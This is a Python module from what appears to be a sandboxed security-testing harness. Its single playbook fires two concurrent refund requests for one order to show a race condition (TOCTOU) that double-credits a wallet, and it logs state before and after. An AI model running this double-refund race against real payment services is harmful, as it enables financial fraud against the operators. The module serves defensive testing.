"""Attack executors, keyed by playbook id (one registry, DRY). Each returns
(AttackPath, before_state, after_state). Add a playbook = add an entry here.
"""
from __future__ import annotations

import asyncio

from .contracts import AttackPath
from .proxy import SafetyProxy


async def run_refund_race(proxy: SafetyProxy) -> tuple[AttackPath, dict, dict]:
    """P1 — refund race / TOCTOU: two concurrent refunds double-credit a wallet."""
    await proxy.post("/admin/reset", json={}, action="reset sandbox")
    await proxy.post("/wallet/topup", json={"amount": 100000}, action="topup wallet (setup)")
    r = await proxy.post("/miniapp/mini_acme/order", json={"amount": 50000}, action="create order (setup)")
    oid = r.json()["order_id"]

    before = (await proxy.get("/state", action="observe state (before race)")).json()
    await asyncio.gather(
        proxy.post("/wallet/refund", json={"order_id": oid}, action="refund #1 (concurrent)"),
        proxy.post("/wallet/refund", json={"order_id": oid}, action="refund #2 (concurrent)"),
        return_exceptions=True,
    )
    after = (await proxy.get("/state", action="observe state (after race)")).json()

    path = AttackPath(
        id=f"race-{oid}",
        hops=list(proxy.steps),
        boundaries_crossed=["wallet <-> mini-app gateway"],
    )
    return path, before, after


ATTACKS = {"P1": run_refund_race}
